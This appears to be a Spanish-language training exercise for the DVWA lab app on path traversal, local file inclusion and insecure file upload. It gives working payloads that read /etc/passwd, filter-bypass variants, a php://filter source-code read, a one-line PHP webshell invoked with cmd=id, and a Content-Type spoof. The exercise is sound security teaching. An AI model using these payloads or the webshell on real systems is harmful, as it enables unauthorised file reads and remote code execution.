# 🏋️ Ejercicio 03: Path traversal y carga de archivos

**Tiempo:** 60 min · **Blanco:** DVWA (File Inclusion, File Upload)

> ⚖️ Subir una webshell es ejecución de código: **solo** en tu laboratorio local.

---

## 🎯 Objetivo

Explotar path traversal/LFI y una carga de archivos insegura.

## Paso 1: Path traversal / LFI

En DVWA (Low) → **File Inclusion**, observa el parámetro `?page=`:

```
?page=../../../../etc/passwd
?page=/etc/passwd
```

**Responde:**
- ¿Leíste `/etc/passwd`? ¿Cuántos `../` hicieron falta?

## Paso 2: Saltar un filtro

Sube el nivel a **Medium** y prueba variantes:

```
?page=....//....//....//etc/passwd
?page=..%2f..%2f..%2fetc%2fpasswd
```

**Responde:**
- ¿Qué filtro aplicó Medium y cómo lo saltaste?

## Paso 3: php://filter (lectura de código)

```
?page=php://filter/convert.base64-encode/resource=../../hackable/flags/fi.php
```

**Responde:**
- ¿Obtuviste el código fuente en Base64? Decodifícalo con Burp Decoder.

## Paso 4: Carga insegura

En **File Upload** (Low), sube una webshell:

```php
<?php system($_GET['cmd']); ?>
```

Luego accede a ella:

```
http://localhost:8080/hackable/uploads/shell.php?cmd=id
```

**Responde:**
- ¿Ejecutó `id`? ¿Qué usuario corre el servidor?

## Paso 5: Saltar validación y defensa

Sube el nivel a **Medium** (valida `Content-Type`) y usa Burp para falsearlo.

**Responde:**
- ¿Cómo saltaste la validación? ¿Qué defensa (lista blanca, guardar fuera del webroot) lo impediría?

---

## ✅ Al terminar

- [ ] Leí `/etc/passwd` por path traversal y salté un filtro
- [ ] Usé `php://filter` para ver código fuente
- [ ] Subí una webshell y logré RCE en el laboratorio

[← Configuración insegura](02-configuracion-insegura.md) · [Siguiente: SSRF y lógica →](04-ssrf-logica.md)